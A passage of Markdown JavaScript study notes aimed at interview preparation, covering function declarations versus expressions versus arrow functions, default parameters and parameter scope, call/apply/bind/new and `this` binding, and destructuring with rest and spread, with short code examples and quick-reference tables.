| `Symbol.isConcatSpreadable`                     | Array concat                  | Flatten control           |

---

## 🧩 28. Summary in Plain English

| Concept                  | Meaning                              |
| ------------------------ | ------------------------------------ |
| **Symbol()**             | Unique private identifier            |
| **Symbol.for()**         | Global shared symbol                 |
| **Symbol.keyFor()**      | Retrieves registry key               |
| **Well-Known Symbols**   | Internal hooks JS uses for built-ins |
| **Hidden Properties**    | Non-enumerable symbol keys           |
| **JSON ignores symbols** | Always stripped from output          |
| **`Symbol.iterator`**    | Makes object iterable                |
| **`Symbol.toPrimitive`** | Customizes type conversion           |

---

## ⚡ Final Takeaway

* **Symbols are unique, immutable identifiers.**
* Use `Symbol()` for private keys; `Symbol.for()` for global keys.
* **Well-Known Symbols** define how the JS engine *talks* to your objects.
* They’re the backbone of meta-programming: controlling iteration, coercion, concatenation, and type behavior.
* JSON and loops ignore symbols by design — for privacy and predictability.

---



---

# **Functions: Declaration vs Expression vs Arrow**

---

## **1️⃣ Quick Summary Table**

| Type            | Syntax                     | Hoisted | `this`                  | `arguments` | Usable as Constructor | Preferred for             |
| --------------- | -------------------------- | ------- | ----------------------- | ----------- | --------------------- | ------------------------- |
| **Declaration** | `function fn() {}`         | ✅ Fully | Dynamic                 | ✅ Yes       | ✅ Yes                 | Traditional functions     |
| **Expression**  | `const fn = function() {}` | ❌ (TDZ) | Dynamic                 | ✅ Yes       | ✅ Yes                 | Inline, conditional funcs |
| **Arrow**       | `const fn = () => {}`      | ❌ (TDZ) | **Lexical (inherited)** | ❌ No        | ❌ No                  | Callbacks, concise logic  |

---

## **2️⃣ Function Declaration**

### **Definition**

A function declared with the `function` keyword **at top level** or inside a block.

```js
function greet(name) {
  return "Hello " + name;
}
```

✅ **Fully hoisted** — both its name and body go to the top of scope during creation phase.

```js
say(); // ✅ Works
function say() {
  console.log("Hi");
}
```

### **Scope**

* Declared inside a block: block-scoped in ES6 (not hoisted outside).
* Declared in global or function scope: available everywhere inside that scope.

### **Can be used before declaration**

Yes — because hoisting initializes the full function object.

### **Has `this` and `arguments`**

* Regular `this` binding rules apply.
* `arguments` object exists by default.

```js
function show() {
  console.log(this, arguments);
}
```

### **Can be used as constructor**

✅ Yes.

```js
function Person(name) {
  this.name = name;
}
new Person("Arjun");
```

---

## **3️⃣ Function Expression**

### **Definition**

A function defined as part of an expression or assignment.

```js
const greet = function(name) {
  return "Hello " + name;
};
```

❌ **Not hoisted** like declarations.
The variable (`greet`) is hoisted but remains **uninitialized (TDZ)** until that line runs.

```js
greet(); // ❌ ReferenceError
const greet = function() {};
```

### **Anonymous vs Named Expression**

```js
// Anonymous
const a = function() {};

// Named
const b = function fn() {};
console.log(b.name); // "fn"
```

✅ Named expressions help in stack traces and recursion.

### **`this` and `arguments`**

Same as declaration — both exist and are dynamically bound.

### **Used as constructor**

✅ Yes, can use `new`.

---

## **4️⃣ Arrow Function**

### **Definition**

Introduced in ES6 for concise syntax and lexical `this`.

```js
const add = (a, b) => a + b;
```

Equivalent to:

```js
const add = function(a, b) {
  return a + b;
}.bind(this);
```

✅ **Compact syntax**, ✅ **lexical `this`**, ❌ **no own `this` or arguments**.

---

### **Hoisting**

❌ Not hoisted (like expressions).
It’s inside the **TDZ** until initialized.

---

### **`this` binding**

Arrow functions **don’t create their own `this`**.
They **capture** `this` from their **lexical environment** (where they’re defined).

```js
const obj = {
  name: "Arjun",
  arrow: () => console.log(this.name),
  normal() { console.log(this.name); },
};
obj.arrow();  // ❌ undefined (this = global)
obj.normal(); // ✅ "Arjun"
```

**Explanation:**

* Arrow’s `this` → outer lexical scope (global in this case)
* Normal function’s `this` → object that called it

---

### **No `arguments` object**

Arrows don’t have `arguments`, `super`, or `new.target`.

```js
const fn = () => console.log(arguments);
fn(1,2,3); // ❌ ReferenceError
```

✅ Workaround: use rest parameters

```js
const fn = (...args) => console.log(args);
```

---

### **Not constructible**

❌ Cannot be called with `new`.

```js
const Person = () => {};
new Person(); // ❌ TypeError: Person is not a constructor
```

---

### **Return behavior**

* If you omit `{}`, the expression after `=>` is automatically returned.

```js
const add = (a, b) => a + b;
```

* For object literals, wrap in parentheses.

```js
const makeObj = () => ({ x: 10 });
```

---

### **`this` in Callbacks (Real-world Difference)**

```js
function Timer() {
  this.seconds = 0;
  setInterval(function() {
    this.seconds++; // ❌ this = window/global
  }, 1000);
}

function TimerFixed() {
  this.seconds = 0;
  setInterval(() => {
    this.seconds++; // ✅ arrow inherits this from TimerFixed
  }, 1000);
}
```

---

## **5️⃣ Hoisting Difference**

| Type                 | Can be called before declaration? | Why                                        |
| -------------------- | --------------------------------- | ------------------------------------------ |
| Function Declaration | ✅ Yes                             | Fully hoisted with body                    |
| Function Expression  | ❌ No                              | Variable hoisted, function not initialized |
| Arrow Function       | ❌ No                              | Variable hoisted, function not initialized |

---

### **Example**

```js
say(); // ✅ works
speak(); // ❌ TDZ
talk(); // ❌ TDZ

function say() { console.log("say"); }
const speak = function() { console.log("speak"); };
const talk = () => console.log("talk");
```

Output:

```
say
ReferenceError
ReferenceError
```

---

## **6️⃣ `this` Binding Comparison**

```js
const obj = {
  regular: function() { console.log(this); },
  arrow: () => console.log(this),
};

obj.regular(); // ✅ this = obj
obj.arrow();   // ❌ this = global (outer scope)
```

✅ Arrow function inherits `this` from surrounding scope
✅ Regular function binds `this` dynamically at call time

---

## **7️⃣ Use Case Summary**

| Use Case                                       | Best Function Type                |
| ---------------------------------------------- | --------------------------------- |
| Object methods needing `this`                  | Function Declaration / Expression |
| Event handlers needing `this`                  | Regular function                  |
| Simple inline callbacks                        | Arrow function                    |
| Preserving outer `this` (e.g., inside classes) | Arrow function                    |
| Constructor functions                          | Declaration / Expression only     |
| Recursive calls                                | Declaration / Named Expression    |

---

## **8️⃣ Inside Classes**

Arrow functions bind to the instance automatically when used inside a class field.

```js
class Counter {
  count = 0;
  inc = () => this.count++;
}
```

✅ `this` stays correct even if passed as callback:

```js
const c = new Counter();
setTimeout(c.inc, 1000); // ✅ Works fine
```

---

## **9️⃣ Memory & Performance Note**

* **Function declarations**: created once, reused (hoisted)
* **Function expressions / arrows**: created at runtime (each call or eval)
* Arrow functions are lightweight syntactically, not necessarily faster.

---

## **🔟 Rapid-Fire Q/A**

| Q                                  | A                                           |
| ---------------------------------- | ------------------------------------------- |
| Are function declarations hoisted? | Yes, fully (with body).                     |
| Do function expressions hoist?     | Only the variable name (TDZ until defined). |
| Arrow function `this`?             | Lexical, from outer scope.                  |
| Arrow function `arguments`?        | Doesn’t exist.                              |
| Can arrow be used as constructor?  | No.                                         |
| Is function expression anonymous?  | Usually yes, but can be named.              |
| Why use arrow in callbacks?        | Keeps `this` from outer scope.              |
| Why avoid arrow in object methods? | They lose object context.                   |
| What’s fastest?                    | Function declaration (compiled early).      |
| Which is cleanest for short logic? | Arrow.                                      |

---

## **11️⃣ Visual Recap Diagram**

```
┌─────────────────────────────┐
│  Function Declaration        │
│  • Hoisted (code + body)     │
│  • Dynamic `this` binding    │
│  • Has `arguments`           │
│  • Can use `new`             │
└─────────────────────────────┘

┌─────────────────────────────┐
│  Function Expression         │
│  • Not hoisted (TDZ)         │
│  • Dynamic `this`            │
│  • Has `arguments`           │
│  • Can use `new`             │
└─────────────────────────────┘

┌─────────────────────────────┐
│  Arrow Function              │
│  • Not hoisted (TDZ)         │
│  • Lexical `this` binding    │
│  • No `arguments`            │
│  • Cannot use `new`          │
└─────────────────────────────┘
```

---

## **12️⃣ Interview Definition**

> “A **Function Declaration** is fully hoisted with its body.
> A **Function Expression** is created at runtime and not hoisted (TDZ applies).
> An **Arrow Function** is a shorter syntax that lexically inherits `this` and lacks its own `arguments`, `super`, and `new.target`.
> Arrow functions are best for callbacks; declarations for reusable logic.”

---

## **13️⃣ Mnemonic**

```
Declaration → Hoisted Hero
Expression  → Runtime Realist
Arrow       → Lexical Minimalist
```

---



---

# ** Default Parameters & Parameter Scope**

---

## **1️⃣ Definition**

Default parameters allow you to **initialize function parameters with default values** if no value or `undefined` is passed.

```js
function greet(name = "Guest") {
  console.log("Hello", name);
}
greet();         // Hello Guest
greet("Arjun");  // Hello Arjun
```

✅ Works only when argument is `undefined`.
❌ `null` or `0` are *valid values* and do **not** trigger the default.

---

## **2️⃣ When Defaults Apply**

| Passed Argument | Parameter Value          |
| --------------- | ------------------------ |
| `undefined`     | Default used             |
| Not passed      | Default used             |
| `null`          | `null` (default skipped) |
| `false`         | `false`                  |
| `0`             | `0`                      |

Example:

```js
function test(x = 10) {
  console.log(x);
}
test();        // 10
test(undefined); // 10
test(null);      // null
test(0);         // 0
```

✅ Only **“no argument” or “undefined”** activates the default.

---

## **3️⃣ Dynamic Defaults**

Default parameters can be **any expression** — not just literals.

```js
function sum(a = 5, b = a * 2) {
  console.log(a + b);
}
sum();    // 15 (a=5, b=10)
sum(3);   // 9 (a=3, b=6)
```

✅ Later defaults can depend on earlier ones.
⚠️ But **earlier defaults can’t use later ones**.

```js
function bad(a = b, b = 2) { console.log(a, b); }
bad(); // ❌ ReferenceError: Cannot access 'b' before initialization
```

Because parameter defaults are evaluated **left to right**, each variable is created in its own **parameter scope** (explained below).

---

## **4️⃣ Parameter Scope (hidden but critical)**

Each function has a **special internal scope** just for parameters and their default expressions.
This is **separate** from the function body’s local scope.

It behaves like this:

1. JS creates a new *Parameter Environment Record*.
2. Parameters (and their default values) live there.
3. After initialization, control moves to the function’s main body scope.

---

### **Parameter Scope Rules**

| Behavior                  | Explanation                                                            |
| ------------------------- | ---------------------------------------------------------------------- |
| Evaluated left → right    | Default expressions can only refer to parameters defined earlier       |
| Temporary Dead Zone (TDZ) | Parameters not yet initialized behave like `let`                       |
| New scope                 | Variables declared inside default expressions don’t leak into the body |
| `var` inside body         | Declared in body’s scope, not parameter scope                          |

---

### **Example: Independent Parameter Scope**

```js
let x = 1;
function test(a = x, b = a + 1) {
  let x = 100;
  console.log(a, b);
}
test(); // 1 2
```

✅ Parameter defaults use **outer (lexical) x**, not the inner one.
Because parameter scope is created **before** the body scope — the `x` inside body doesn’t exist yet.

---

## **5️⃣ TDZ inside Parameter Scope**

```js
function f(a = b, b = 2) {
  console.log(a, b);
}
f(); // ❌ ReferenceError: Cannot access 'b' before initialization
```

✅ `b` is in TDZ when `a` tries to use it.
Parameters are evaluated left-to-right, and each default expression runs *as it’s encountered*.

---

## **6️⃣ Interaction Between Parameters and Body**

```js
let y = 10;
function demo(x = y) {
  let y = 20;
  console.log(x);
}
demo(); // 10
```

✅ Default `x = y` uses **outer y (10)**, not inner (20),
because `y` inside body isn’t initialized during parameter evaluation.

---

## **7️⃣ Default Expression Has Its Own Lexical Scope**

You can even **declare variables inside default expressions**.

```js
function fn(a = (function() {
  let x = 5;
  return x * 2;
})()) {
  console.log(a);
}
fn(); // 10
```

✅ That inner IIFE runs **in its own lexical environment**,
completely separate from both parameter and body scopes.

---

## **8️⃣ Using Functions as Default Values**

Defaults can reference other functions safely — since function declarations are hoisted.

```js
function defaultFn() {
  return 5;
}
function calc(a = defaultFn()) {
  console.log(a);
}
calc(); // 5
```

✅ Works fine because `defaultFn` is in the **outer lexical scope** and available during parameter initialization.

---

## **9️⃣ Interaction with `arguments` Object**

Default parameters **break the link** between parameter names and `arguments` object.

```js
function test(a = 10) {
  console.log(a, arguments[0]);
  a = 99;
  console.log(a, arguments[0]);
}
test(); // 10 undefined → 99 undefined
```

✅ `arguments` doesn’t track changes when defaults are used.

But **without defaults**, they stay linked:

```js
function normal(a) {
  console.log(a, arguments[0]);
  a = 99;
  console.log(a, arguments[0]);
}
normal(10); // 10 10 → 99 99
```

---

## **🔟 Default Parameter Scope + Arrow Functions**

Defaults can capture variables from **outer lexical scope**, including `this`.

```js
const obj = {
  value: 10,
  show(x = () => this.value) {
    console.log(x());
  }
};
obj.show(); // 10
```

✅ Arrow inside default param uses lexical `this` from **obj.show**, not global.

---

## **11️⃣ `undefined` vs `null` Trap**

```js
function f(a = 5) {
  console.log(a);
}
f(undefined); // 5 ✅ default triggers
f(null);      // null ❌ default skipped
```

✅ `undefined` triggers the default.
✅ `null` is treated as an actual value.

---

## **12️⃣ Computed Defaults**

Defaults can call functions, access objects, or even throw errors.

```js
function must(param = required()) {
  return param;
}
function required() {
  throw new Error("Missing parameter");
}
must(); // ❌ Error: Missing parameter
```

✅ Common pattern for “required parameters”.

---

## **13️⃣ Reference Dependencies Between Defaults**

```js
function complex(a = 1, b = a + 2, c = b + 3) {
  console.log(a, b, c);
}
complex(); // 1 3 6
```

✅ Works left → right.
⚠️ Reversing order breaks it:

```js
function broken(a = c, b = 2, c = 3) {}
broken(); // ❌ ReferenceError
```

---

## **14️⃣ Rest + Default Together**

You can mix defaults with rest parameters:

```js
function mix(a = 1, ...rest) {
  console.log(a, rest);
}
mix();          // 1 []
mix(10, 20, 30) // 10 [20, 30]
```

✅ Works fine, but **rest must always come last**.

---

## **15️⃣ Default Parameters Inside Arrow Functions**

Arrow functions can use defaults too.

```js
const greet = (name = "User") => console.log("Hi", name);
greet(); // Hi User
```

✅ Same semantics as regular functions.
❌ Still no `arguments` object.

---

## **16️⃣ Memory Model & Timeline**

| Phase                              | What Happens                  |
| ---------------------------------- | ----------------------------- |
| **1. Creation**                    | Parameter environment created |
| **2. Initialize defaults (L → R)** | Each parameter evaluated      |
| **3. TDZ for later params**        | Active until initialized      |
| **4. Function body scope created** | Separate from parameters      |
| **5. Execution begins**            | Defaults locked, body starts  |

---

## **17️⃣ Rapid-Fire Q/A**

| Q                                  | A                                            |
| ---------------------------------- | -------------------------------------------- |
| When is a default parameter used?  | When argument is missing or undefined        |
| Are defaults hoisted?              | No, evaluated at call time                   |
| Can one default depend on another? | Yes, if it’s declared earlier                |
| Can defaults use outer scope vars? | Yes                                          |
| Can defaults use inner scope vars? | No (they don’t exist yet)                    |
| When is parameter scope created?   | Before function body scope                   |
| Do defaults affect `arguments`?    | Yes, they break linkage                      |
| What happens if default throws?    | Function call aborts                         |
| Can you access `this` in defaults? | Yes, lexically (for arrow or method context) |
| Are defaults evaluated lazily?     | Yes — only if argument is missing            |

---

## **18️⃣ Visual Flow Diagram**

```
Call Function  ──────► Create Parameter Scope
                        │
                        ├── Evaluate param1 (undefined → default)
                        ├── Evaluate param2 (depends on param1)
                        ├── Create function body scope
                        └── Execute body with resolved values
```

✅ Defaults are evaluated **per call**,
✅ Parameter scope destroyed after initialization.

---

## **19️⃣ Interview Definition**

> “Default parameters in JS allow assigning fallback values when an argument is missing or undefined.
> They are evaluated left-to-right inside a separate parameter scope before the function body runs.
> Defaults can depend on earlier parameters, access outer variables, but not inner ones.
> The `arguments` object is decoupled when defaults are used.”

---

## **20️⃣ Key Differences Summary**

| Concept           | Regular Params      | Default Params               |
| ----------------- | ------------------- | ---------------------------- |
| Scope             | Function body scope | Separate parameter scope     |
| Hoisting          | No                  | No                           |
| `arguments` sync  | Yes                 | No                           |
| `this` accessible | Yes                 | Yes                          |
| TDZ behavior      | No                  | Yes (per parameter)          |
| Dependency        | N/A                 | Can depend on earlier params |

---



---

# ** `call()`, `apply()`, `bind()`, and `new`**

---

## **1️⃣ Purpose Overview**

All four relate to **function invocation context** — how and where `this` is set during function execution.

| Keyword / Method | Purpose                                              | Immediate Execution?        | `this` Binding |
| ---------------- | ---------------------------------------------------- | --------------------------- | -------------- |
| `call()`         | Call function with custom `this` and arguments list  | ✅ Yes                       | Explicit       |
| `apply()`        | Call function with custom `this` and arguments array | ✅ Yes                       | Explicit       |
| `bind()`         | Create new function with permanently bound `this`    | ❌ No (returns new function) | Explicit       |
| `new`            | Create object from constructor                       | ✅ Yes (via constructor)     | New object     |

---

## **2️⃣ Internal Concepts**

When a function executes, JavaScript binds its `this` dynamically based on **call type**.
If multiple rules conflict, **the binding priority decides** which rule wins.

### **Priority Order**

```
new  >  bind  >  call/apply  >  implicit  >  default
```

---

## **3️⃣ `call()` — Direct Explicit Call**

### **Syntax**

```js
func.call(thisArg, arg1, arg2, ...)
```

### **Behavior**

* Executes function **immediately**.
* Manually sets `this` to `thisArg`.
* Accepts arguments **individually**.

### **Example**

```js
function greet(msg, place) {
  console.log(`${msg}, ${this.name} from ${place}`);
}

const user = { name: "Arjuna" };

greet.call(user, "Hello", "Uttarakhand");
// "Hello, Arjuna from Uttarakhand"
```

### **Mechanism (internally)**

1. Temporarily assigns the function as a property of `thisArg`.
2. Executes the function.
3. Deletes the temporary property.
4. Returns the result.

Pseudo-code:

```js
thisArg.tempFn = greet;
thisArg.tempFn("Hello", "Uttarakhand");
delete thisArg.tempFn;
```

If `thisArg` is `null` or `undefined`, non-strict mode defaults to `globalThis`.

---

## **4️⃣ `apply()` — Explicit with Array Arguments**

### **Syntax**

```js
func.apply(thisArg, [argsArray])
```

### **Behavior**

* Same as `.call()`, but arguments passed as an **array-like**.
* Useful when you already have an array of arguments.

### **Example**

```js
function sum(a, b, c) {
  console.log(a + b + c, this.tag);
}

const obj = { tag: "Total" };
sum.apply(obj, [1, 2, 3]);
// 6 "Total"
```

---

## **5️⃣ `bind()` — Permanent Binding (No Immediate Call)**

### **Syntax**

```js
const boundFn = func.bind(thisArg, arg1, arg2, ...)
```

### **Behavior**

* Does **not execute immediately**.
* Returns a **new function** with:

  * Fixed `this`
  * Pre-set arguments (partial application)

### **Example**

```js
function multiply(x, y) { return x * y; }
const double = multiply.bind(null, 2);
console.log(double(10)); // 20
```

### **Features**

* `.bind()` creates a **copy** of the function.
* Its `this` cannot be re-bound using `.call()` or `.apply()`.
* `new` overrides `.bind()` when constructing.

```js
function User(name) { this.name = name; }
const bound = User.bind({ name: 'Bound' });
const u = new bound('Arjuna');
console.log(u.name); // "Arjuna"
```

> `new` wins over `.bind()`

---

## **6️⃣ `new` — Constructor Call**

### **Syntax**

```js
new Func(arg1, arg2, ...)
```

### **Internal Steps**

1. A new empty object `{}` is created.
2. `this` is bound to that new object.
3. The function body runs.
4. If the function doesn’t return an object, the new object is returned automatically.

### **Example**

```js
function Car(model) {
  this.model = model;
}
const c = new Car('Mustang');
console.log(c.model); // 'Mustang'
```

### **Special Case**

If the constructor returns an object explicitly, that object is returned instead.

```js
function Vehicle() {
  this.type = 'bike';
  return { type: 'truck' };
}
console.log(new Vehicle().type); // 'truck'
```

---

## **7️⃣ Interaction Hierarchy (When Combined)**

When multiple binding types occur, these priorities apply:

| Scenario                   | Result                    | Reason              |
| -------------------------- | ------------------------- | ------------------- |
| `new fn.call(obj)`         | `this` = new instance     | `new` beats `call`  |
| `new (fn.bind(obj))`       | `this` = new instance     | `new` beats `bind`  |
| `fn.bind(obj).call(other)` | `this` = obj              | `bind` beats `call` |
| `fn.call(obj)`             | `this` = obj              | explicit binding    |
| `fn()`                     | `this` = global/undefined | default binding     |

**Hierarchy Order:**

```
new → bind → call/apply → implicit → default
```

---

## **8️⃣ Detailed Examples by Priority**

### **A) new > bind**

```js
function A(x) { this.x = x; }
const bound = A.bind({ x: 99 });
const inst = new bound(5);
console.log(inst.x); // 5
```

`new` creates a fresh instance; `.bind()`’s `this` is ignored.

---

### **B) bind > call/apply**

```js
function show() { console.log(this.id); }
const obj1 = { id: 1 };
const obj2 = { id: 2 };

const bound = show.bind(obj1);
bound.call(obj2); // 1
bound.apply(obj2); // 1
```

Bound function retains `obj1` regardless of `.call()` or `.apply()` later.

---

### **C) call/apply > implicit**

```js
const obj1 = { name: 'A' };
const obj2 = {
  name: 'B',
  say() { console.log(this.name); }
};
obj2.say.call(obj1); // "A"
```

Even though `say` is a method of `obj2`, `call()` overrides the implicit binding.

---

### **D) Implicit > Default**

```js
const obj = {
  val: 42,
  show() { console.log(this.val); }
};
obj.show(); // 42 (implicit)
const ref = obj.show;
ref(); // undefined / globalThis.val
```

---

## **9️⃣ Difference Between call(), apply(), and bind()**

| Feature               | `call()`          | `apply()`       | `bind()`                  |
| --------------------- | ----------------- | --------------- | ------------------------- |
| Executes immediately? | ✅ Yes             | ✅ Yes           | ❌ No                      |
| Args format           | List              | Array           | List                      |
| Returns               | Function result   | Function result | New bound function        |
| Can be re-bound?      | Yes               | Yes             | No (permanent)            |
| Common use            | Simple invocation | Array arguments | Callbacks, event handlers |

---

## **🔟 Edge Behavior**

### **Arrow Functions**

* No `this` of their own.
* `.call()`, `.apply()`, `.bind()` have **no effect** on them.

```js
const arrow = () => console.log(this);
arrow.call({ msg: 'ignored' }); // same as outer scope
```

---

### **Function Borrowing**

Using `.call()` or `.apply()` to use another object’s method:

```js
const car = { speed: 100 };
function showSpeed() { console.log(this.speed); }

showSpeed.call(car); // 100
```

---

### **Partial Application with `bind()`**

You can pre-fill arguments.

```js
function add(a, b) { return a + b; }
const add5 = add.bind(null, 5);
console.log(add5(10)); // 15
```

---

## **11️⃣ Performance Tip**

* `bind()` creates a **new function object** every time.
* Avoid repeated `.bind()` calls inside loops.
* For callbacks inside classes, bind once in constructor or use arrow functions.

---

## **12️⃣ Real-World Use Cases**

### **Event Handler in Classes**

```js
class Button {
  constructor() {
    this.label = "Click Me";
    this.handle = this.handle.bind(this); // preserve this
  }
  handle() {
    console.log(this.label);
  }
}
```

### **Reusing Methods Across Objects**

```js
const person = {
  show() { console.log(`${this.name}`); }
};
const user = { name: 'Arjuna' };
person.show.call(user); // "Arjuna"
```

### **Dynamic Argument Spreading**

```js
const nums = [1, 2, 3, 4];
console.log(Math.max.apply(null, nums)); // 4
```

---

## **13️⃣ Strict Mode Impact**

In strict mode:

* Default binding (`fn()`) → `this = undefined`.
* `.call(null)` or `.apply(null)` keeps `this = null`, doesn’t auto-convert to `globalThis`.

```js
"use strict";
function show() { console.log(this); }

show(); // undefined
show.call(null); // null
```

---

## **14️⃣ Summary — Who Wins When**

| Combination                | Winner          | `this` Value               |
| -------------------------- | --------------- | -------------------------- |
| `new Fn.bind(obj)`         | new             | New instance               |
| `Fn.bind(obj).call(other)` | bind            | `obj`                      |
| `Fn.call(obj)`             | call            | `obj`                      |
| `obj.fn()`                 | implicit        | `obj`                      |
| `fn()`                     | default         | global / undefined         |
| `arrowFn.call(obj)`        | arrow (lexical) | inherited from outer scope |

---

## **15️⃣ Mnemonic**

> **new > bind > call/apply > implicit > default**
> and **arrow** doesn’t care — it inherits.

---

## **16️⃣ Quick Interview Summary**

**Q:** Difference between call, apply, and bind?
**A:**

* `call`: invoke immediately with arguments list.
* `apply`: invoke immediately with array of arguments.
* `bind`: doesn’t invoke, returns permanently bound function.

**Q:** What happens if you use `new` with a bound function?
**A:** `new` overrides the binding and uses the new instance as `this`.

**Q:** Can `bind()` change `this` for arrow functions?
**A:** No — arrow functions inherit `this` lexically.

**Q:** Which binding has the highest priority?
**A:** `new` > `bind` > `call/apply` > implicit > default.

---



---

# ** Destructuring, Rest, and Spread**

---

## **1️⃣ Definition**

* **Destructuring** → Extract (unpack) values from arrays or objects into variables.
* **Rest (`...`)** → Collect remaining values into an array/object.
* **Spread (`...`)** → Expand elements of an array/object into individual entries.

---

## **2️⃣ Array Destructuring**

You can unpack array elements easily:

```js
const arr = [10, 20, 30, 40];
const [a, b, ...rest] = arr;
console.log(a, b, rest); // 10 20 [30, 40]
```

---

### ✅ Skip elements

```js
const [first, , third] = arr;
console.log(first, third); // 10 30
```

The commas skip positions.

---

### ✅ Default values

Default applies when the value is `undefined`:

```js
const [x = 1, y = 2] = [undefined];
console.log(x, y); // 1, 2
```

⚠️ Default values **do not apply** to `null`:

```js
const [x = 1] = [null];
console.log(x); // null
```

---

### ✅ Nested array destructuring

```js
const nested = [1, [2, 3]];
const [a, [b, c]] = nested;
console.log(a, b, c); // 1 2 3
```

---

### ✅ Swap values using destructuring

```js
let a = 5, b = 10;
[a, b] = [b, a];
console.log(a, b); // 10 5
```

---

## **3️⃣ Object Destructuring**

Allows you to extract properties by name:

```js
const user = { name: "Arjun", age: 27, country: "India" };
const { name, age } = user;
console.log(name, age); // "Arjun" 27
```

---

### ✅ Rename variables

```js
const { name: userName } = user;
console.log(userName); // "Arjun"
```

---

### ✅ Default values

```js
const { role = "Developer" } = user;
console.log(role); // "Developer"
```

Default only applies if the property is missing or `undefined`.

---

### ✅ Nested destructuring

```js
const person = { info: { city: "Delhi", pin: 110001 } };
const { info: { city } } = person;
console.log(city); // "Delhi"
```

⚠️ If `info` is `undefined`, this throws:

```js
const person = {};
const { info: { city } } = person; // ❌ TypeError
```

✅ Safe version:

```js
const { info: { city } = {} } = person;
console.log(city); // undefined
```

---

### ✅ Destructure with existing variables

You must wrap in parentheses:

```js
let a;
({ a } = { a: 5 });
console.log(a); // 5
```

Without parentheses, `{}` is interpreted as a block, not an object literal.

---

## **4️⃣ Rest Operator (`...`)**

Used to **collect remaining** elements or properties.

### **Array Example**

```js
const [x, ...y] = [1, 2, 3, 4];
console.log(y); // [2, 3, 4]
```

### **Object Example**

```js
const { name, ...rest } = { name: "A", age: 30, city: "Goa" };
console.log(rest); // { age: 30, city: "Goa" }
```

⚠️ **Must be last:**

```js
const { a, ...b, c } = obj; // ❌ SyntaxError
```

---

### **Cannot be used in the left of assignment outside destructuring:**

```js
const ...x = [1,2,3]; // ❌ SyntaxError
```

---

## **5️⃣ Spread Operator (`...`)**

Used to **expand** elements (arrays, objects, iterables).

### **Array Expansion**

```js
const arr1 = [1, 2];
const arr2 = [...arr1, 3, 4];
console.log(arr2); // [1, 2, 3, 4]
```

---

### **Function Arguments**

```js
function add(a, b, c) { return a + b + c; }
const nums = [1, 2, 3];
console.log(add(...nums)); // 6
```

---

### **Object Expansion**

```js
const user = { name: "Arjun" };
const user2 = { ...user, age: 27 };
console.log(user2); // { name: "Arjun", age: 27 }
```

---

### ✅ Copying (Shallow Copy)

```js
const obj = { x: 10, nested: { y: 20 } };
const copy = { ...obj };
copy.x = 99;
console.log(obj.x); // 10 (safe)
copy.nested.y = 50;
console.log(obj.nested.y); // 50 (shared reference)
```

⚠️ Spread only performs **shallow copy**.

---

### ✅ Merge Objects

```js
const o1 = { a: 1, b: 2 };
const o2 = { b: 3, c: 4 };
const merged = { ...o1, ...o2 };
console.log(merged); // { a: 1, b: 3, c: 4 }
```

Later properties overwrite earlier ones.

---

## **6️⃣ Deep Copy Reminder**

Spread copies one level deep:

```js
const obj = { a: { b: 1 } };
const copy = { ...obj };
copy.a.b = 2;
console.log(obj.a.b); // 2 (shared reference)
```

For deep copy:

```js
const deep = structuredClone(obj);
// or
const deep = JSON.parse(JSON.stringify(obj));
```

---

## **7️⃣ Mixed Destructuring**

```js
const data = {
  id: 1,
  info: {
    name: "Arjun",
    hobbies: ["gaming", "coding"]
  }
};

const {
  info: { name, hobbies: [firstHobby] }
} = data;

console.log(name, firstHobby); // Arjun gaming
```

---

## **8️⃣ Edge Cases & Gotchas**

| Case                              | Explanation                                       |
| --------------------------------- | ------------------------------------------------- |
| `const [a, b] = [b, a];`          | ❌ ReferenceError — `b` isn’t defined yet.         |
| `const { length } = "hello";`     | ✅ Works (string object has length).               |
| `const [...x] = 123;`             | ❌ TypeError — numbers are not iterable.           |
| `const [x] = new Set([5, 6]);`    | ✅ Works — Set is iterable.                        |
| `const { 0: first } = ['A','B'];` | ✅ Works — arrays are objects with numeric keys.   |
| `const { toString } = 123;`       | ✅ Works — primitives are auto-boxed into objects. |

---

## **9️⃣ Destructuring Defaults vs Undefined**

```js
const [a = 1] = [undefined]; // a = 1
const [b = 2] = [null];      // b = null
```

Only triggers if the element is **undefined** — not if it’s **null** or any falsy value.

---

## **🔟 Combining Rest & Destructuring**

### **Array**

```js
const [first, ...others] = [1, 2, 3];
console.log(first, others); // 1 [2,3]
```

### **Object**

```js
const obj = { a: 1, b: 2, c: 3 };
const { a, ...rest } = obj;
console.log(a, rest); // 1 { b:2, c:3 }
```

---

## **11️⃣ Spread vs Rest (Core Comparison)**

| Operation    | Behavior                    | Example                        |
| ------------ | --------------------------- | ------------------------------ |
| **Spread**   | Expands elements            | `[...arr]`, `{...obj}`         |
| **Rest**     | Collects remaining elements | `[a, ...rest]`, `{a, ...rest}` |
| **Position** | Used in assignment / call   | Used in destructuring          |
| **Purpose**  | Expansion                   | Collection                     |

Mnemonic:

> **Spread expands, Rest collects.**

---

## **12️⃣ Common Interview Traps**

| Trick                            | Explanation                               |
| -------------------------------- | ----------------------------------------- |
| `let {a,b} = null;`              | ❌ TypeError (can’t destructure from null) |
| `let {x=5} = {};`                | ✅ Default works when undefined            |
| `let {x:y=5} = {}`               | ✅ Renamed + default                       |
| `let [,,third] = [1,2,3];`       | ✅ third = 3                               |
| `const {x} = {x: undefined};`    | ✅ x = undefined                           |
| `const {x=10} = {x: undefined};` | ✅ x = 10                                  |
| `const {x=10} = {x: null};`      | ✅ x = null                                |
| `const {a: {b}} = {};`           | ❌ TypeError (a is undefined)              |

---

## **13️⃣ Performance Insight**

* Destructuring is syntactic sugar — no significant runtime cost.
* Spread/rest with large objects or nested copies is **shallow**, so it doesn’t copy deep data structures.
* For big nested clones, prefer libraries (`lodash.cloneDeep`, `structuredClone`).

---

## **14️⃣ Rapid-Fire Q/A**

**Q:** What’s the difference between rest and spread?
**A:** Rest collects remaining elements; spread expands them.

**Q:** Can you use rest before another property?
**A:** No — rest must be last.

**Q:** Is spread a deep copy?
**A:** No, it’s shallow.

**Q:** Can you destructure from null or undefined?
**A:** No — throws `TypeError`.

**Q:** Can destructuring be nested?
**A:** Yes, deeply for both arrays and objects.

**Q:** Does order matter in object destructuring?
**A:** No — matched by key, not position.

**Q:** Can you rename variables during destructuring?
**A:** Yes — `const {x: newName}`.

**Q:** Can spread merge arrays and objects?
**A:** Yes, merges both but overwrites duplicate keys.

---

## **15️⃣ Summary Table**

| Feature           | Symbol     | Purpose           | Works On                 | Behavior                |
| ----------------- | ---------- | ----------------- | ------------------------ | ----------------------- |
| **Destructuring** | `[]`, `{}` | Extract data      | Arrays, Objects          | Pattern-based unpacking |
